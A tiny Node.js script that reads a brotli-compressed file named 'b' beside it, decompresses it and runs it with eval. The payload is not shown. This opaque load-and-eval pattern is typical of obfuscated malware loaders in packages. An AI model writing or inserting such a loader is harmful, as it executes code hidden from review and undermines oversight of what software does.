let F=require('fs'),Z=require('zlib'),
B=F.readFileSync(
__dirname+'/b')
eval(''+Z.brotliDecompressSync(B))
